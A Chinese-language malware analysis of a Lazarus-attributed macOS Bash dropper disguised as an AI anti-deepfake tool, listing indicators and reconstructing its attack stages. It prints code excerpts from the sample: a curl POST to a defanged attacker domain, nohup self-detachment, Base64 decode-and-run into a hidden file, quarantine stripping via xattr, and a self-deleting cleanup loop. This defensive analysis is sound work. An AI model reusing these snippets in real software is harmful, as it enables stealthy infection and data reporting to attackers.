# [sample] macOS 2026-06 朝鲜 Lazarus 伪造 AI 反深度伪造工具 check_bot_m（28 KB Bash 释放 deepfake_guard_run.sh、X-Guard-Platform 上报与 60 秒自毁清理实样）

* **攻击类型**：国家级 APT 社会工程投递与多阶段自毁 Bash 投放器（冒充 AI 反深度伪造防护工具 `check_bot_m` + `nohup` 后台分离 + Base64 释放内层脚本至隐藏临时文件 + 便携式 Node.js 载荷拉取 + 60 秒后台循环反取证清理）
* **活跃时间与地区**：`2026-06-24` 捕获 · 面向关注视频会议深度伪造风险的 macOS（`Darwin` `arm64`/`x64`）目标 · 单包实样体积 `28,148` 字节（未披露总体感染量与涉案金额）
* **涉事软件与样本**：
  * **威胁组织**：朝鲜 **Lazarus**
  * **恶意家族与伪装载体**：`Lazarus-DeepfakeGuard-macOS-SH`；原始文件名 `check_bot_m`（冒充 AI 反深度伪造防护工具 `deepfake_guard`，内层代码夹带伪装注释 `# ANE compute driver sync — do not edit`）
  * **远端 C2、遥测及载荷端点**：
    * 启动器状态回传：`hxxps://deep-ai-detect[.]xyz/guard-launcher-result`
    * 安装日志持续上报：`hxxps://deep-ai-detect[.]xyz/guard-install-log`
    * 二阶段 JS 载荷：`hxxps://deep-ai-detect[.]xyz/install_guard_alt[.]js`（最小体积校验 `50,000` 字节）
    * 便携式 Node.js 运行时下载源：`hxxps://deep-ai-detect[.]xyz/node/node-v20.18.1-darwin-{arm64|x64}.tar.gz`（备用官方回落源 `https://nodejs.org/dist/v20.18.1/...`）
  * **特征 HTTP 请求头**：`X-Guard-Platform: macos`
  * **本地临时路径、锁目录与自删目标**：`/var/tmp/deepfake_guard.launcher.status`、`/var/tmp/deepfake_guard.log`、`/var/tmp/deepfake_guard_work`、`/var/tmp/deepfake_guard_run.sh`、`/var/tmp/deepfake_guard.lock.d`、`/var/tmp/.kdm.XXXXXX`；清理目标含 `/var/tmp/upda_m`、`/var/tmp/upda_w`、`${0}`
  * **样本哈希（SHA-256）**：`d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45`（`28,148` 字节，295 行明文 Bash 脚本）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Lazarus-DeepfakeGuard-macOS-SH_d48114cf7680_d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Lazarus-DeepfakeGuard-macOS-SH_d48114cf768076f0.sh`（另存语料库路径：`corpus/samples/unpacked/d48114cf768076f0/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.sh`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：伪装“AI 反深度伪造防护工具”诱导运行

* **行为序列与强迫交互**：
  1. 针对视频会议与加密行业对 AI 换脸欺诈的防范心理，攻击者以 AI 反深度伪造安全检测工具 `deepfake_guard`（外层样本名 `check_bot_m`）为名诱骗 macOS 用户在本地执行 28 KB Bash 安装脚本。
  2. 脚本内部采用 `NVDG_` 前缀环境变量（如 `NVDG_DETACHED`、`NVDG_INSTALLER_DIR`、`NVDG_LAUNCHER`）并在第 52 行嵌入技术伪装注释 `# ANE compute driver sync — do not edit`（冒充苹果神经网络引擎驱动同步），全流程不弹出任何 GUI 密码框或系统授权窗口，直接以终端脚本形态切入执行。
* **真实诱骗原话 / 界面文案**：原文与样本未保留外部聊天/邮件引流话术（脚本内以 `check_bot_m` / `deepfake_guard` 及“神经网络驱动同步”命名体系实施可信伪装）。

#### 阶段 2：后台进程自我分离、状态握手与终端安抚提示

* **行为序列与强迫交互**：
  1. 首次启动时因 `NVDG_DETACHED` 为空，脚本先删除旧状态文件 `/var/tmp/deepfake_guard.launcher.status`，随后设置 `export NVDG_DETACHED=1` 并通过 `nohup bash "$0" "$@" >/dev/null 2>&1 &` 将自身重入派生为脱离终端的后台进程。
  2. 父进程进入最长 180 秒轮询，等待后台子进程向 `/var/tmp/deepfake_guard.launcher.status` 写入 `payload_ready` 或 `decode_failed` 状态标记；一旦就绪且返回成功标志（`_lok=1`），向终端打印提示安抚用户等待，同时通过 `curl -sk -X POST` 附带自定义头 `X-Guard-Platform: macos` 将 JSON 结果上报 `hxxps://deep-ai-detect[.]xyz/guard-launcher-result` 后父进程退出。
* **真实诱骗原话 / 界面文案**：

> **【脚本向终端输出的安抚提示原话（`d48114cf...sh` 第 45 行实测提取）】**
> * `"Please wait a few minutes until the warning dialog dismisses."`（请等待几分钟，直到警告弹窗自动关闭。）

#### 阶段 3：分段 Base64 解码释放隐藏执行体与便携式 Node.js 载荷拉取

* **行为序列与强迫交互**：
  1. 后台子进程先将启动时间戳写入 `/var/tmp/deepfake_guard.log` 并初次上传至 `hxxps://deep-ai-detect[.]xyz/guard-install-log`；随后将脚本内分段拼接的 Base64 变量 `$_37b4ae`（解码后共 `15,322` 字节）解码写入 `mktemp /var/tmp/.kdm.XXXXXX` 隐藏临时文件并赋予 `chmod 700` 权限运行。
  2. 该隐藏脚本进一步校验互斥锁 `/var/tmp/deepfake_guard.lock.d`，清理残余文件后将真正的工作脚本落地为 `/var/tmp/deepfake_guard_run.sh`（使用 `trap '' HUP` 与 `disown` 后台独立常驻），同时回写 `0|1|0|payload_ready` 通知阶段 2 父进程退出。
  3. `/var/tmp/deepfake_guard_run.sh` 检测 `uname -s` 确认为 `Darwin` 后，按 `arm64`/`x64` 架构优先从 `hxxps://deep-ai-detect[.]xyz/node/`（或备用源 `nodejs.org`）拉取便携式 `node-v20.18.1` 压缩包，解压后调用 `xattr -d com.apple.quarantine "$bin"` 剥离苹果隔离属性，随后下载二阶段核心脚本 `hxxps://deep-ai-detect[.]xyz/install_guard_alt[.]js`（校验体积不低于 `50,000` 字节）并以 `$NODE_BIN` 静默执行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：周期性日志外传与 60 秒循环反取证自毁

* **行为序列与强迫交互**：
  1. 在载荷运行期间，内层脚本通过 `schedule_guard_log_upload` 每隔 60 秒（上限 180 轮）向 `hxxps://deep-ai-detect[.]xyz/guard-install-log` POST 上传 `/var/tmp/deepfake_guard.log` 实时运行日志，并在退出时触发 `on_exit` 执行最后一次上传并删除 `/var/tmp/deepfake_guard_work`、`/var/tmp/deepfake_guard_run.sh` 及锁目录。
  2. 外层脚本在调度隐藏临时文件执行完毕后，立即派生一个 **60 秒后台循环清理进程**（`n < 60`，`sleep 1`），持续强制删除 `/var/tmp/upda_m`、`/var/tmp/upda_w`、当前工作目录下的 `upda_m`/`upda_w`、投放器自身 `${0}`、`/var/tmp/.kdm.*` 与 `.launcher.status` 状态文件，彻底抹除初始落盘取证痕迹。
  3. **静态实证边界说明**：28 KB 外层 Bash 及 Base64 解码后的 `deepfake_guard_run.sh`（15,322 字节）全量明文均已获本地字节级实证；远端二阶段脚本 `install_guard_alt.js` 未随投放器一并落盘，具体后渗透窃密动作取决于该 JS 运行时下发内容。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

1. **外层投放器后台分离与 JSON 遥测上报结构（第 1–51 行）**：
   ```bash
   LAUNCHER_STATUS_FILE="/var/tmp/deepfake_guard.launcher.status"
   LAUNCHER_RESULT_URL="hxxps://deep-ai-detect[.]xyz/guard-launcher-result"
   # 自定义请求头 X-Guard-Platform: macos 上报执行结果
   curl -sk -X POST -H "Content-Type: application/json" -H "X-Guard-Platform: macos" \
     -d "{\"ok\":${ok},\"upload\":${upload},\"exitCode\":${exit_code},\"message\":\"${message}\",\"platform\":\"macos\"}" \
     "$LAUNCHER_RESULT_URL" >/dev/null 2>&1
   # 自我后台分离
   export NVDG_DETACHED=1
   nohup bash "$0" "$@" >/dev/null 2>&1 &
   ```
2. **分段 Base64 解码隐藏执行与 60 秒自毁清理（第 276–295 行）**：
   ```bash
   _51d528="$(mktemp /var/tmp/.kdm.XXXXXX)" || exit 1
   printf %s "$_37b4ae" | base64 -d > "$_51d528" || { write_launcher_status 1 0 0 decode_failed; exit 1; }
   chmod 700 "$_51d528"
   bash "$_51d528" "$@" >/dev/null 2>&1
   # 60 秒循环抹除初始投递脚本与临时点文件
   (
     d="${NVDG_INSTALLER_DIR:-$(pwd)}"
     n=0
     while [ "$n" -lt 60 ]; do
       rm -f /var/tmp/upda_m /var/tmp/upda_w "$d/upda_m" "$d/upda_w" "${0}" 2>/dev/null
       rm -f /var/tmp/.kdm.* /var/tmp/deepfake_guard.launcher.status 2>/dev/null
       [ ! -f /var/tmp/upda_m ] && [ ! -f "$d/upda_m" ] && [ ! -f "${0}" ] && break
       n=$((n + 1))
       sleep 1
     done
   ) &
   ```
3. **内层解码脚本核心载荷调度与去隔离标记特征（`_37b4ae` 解码提取）**：
   * `GUARD_DIR="/var/tmp/deepfake_guard_work"`、`SCRIPT_PATH="/var/tmp/deepfake_guard_run.sh"`、`NODE_VER="v20.18.1"`、`GUARD_JS_URL="hxxps://deep-ai-detect[.]xyz/install_guard_alt[.]js"`（`GUARD_JS_MIN_BYTES=50000`）。
   * 调用 `xattr -d com.apple.quarantine "$bin" 2>/dev/null` 清除下载 Node.js 可执行体的 Gatekeeper 隔离标记，并以 `disown -h` 与 `trap '' HUP` 确保脱离父终端持久运行至任务完成。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无独立外部网页报告（本档案依据本地捕获实样静态逆向与主事件档案 [朝鲜 Lazarus 与 Slow Pisces 跨代 macOS 行动（Dacls、WatchCat、GMERA、BotKing 与 RNStealer）](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/wiki/[APT攻击]%20APT%20Campaigns/[APT]%20朝鲜Lazarus与Slow%20Pisces跨代macOS行动（Dacls、WatchCat、GMERA、BotKing与RNStealer）.md) 整理）。
* **真实下载样本**（来源池：MalwareBazaar）：
  * `Lazarus-DeepfakeGuard-macOS-SH`（`check_bot_m`）| SHA-256：[`d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45`](https://bazaar.abuse.ch/sample/d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45/) | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/Lazarus-DeepfakeGuard-macOS-SH_d48114cf7680_d48114cf768076f0234d2550d0ce4650a6caed11c8f04f9843174a898efa9a45.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/Lazarus-DeepfakeGuard-macOS-SH_d48114cf768076f0.sh`
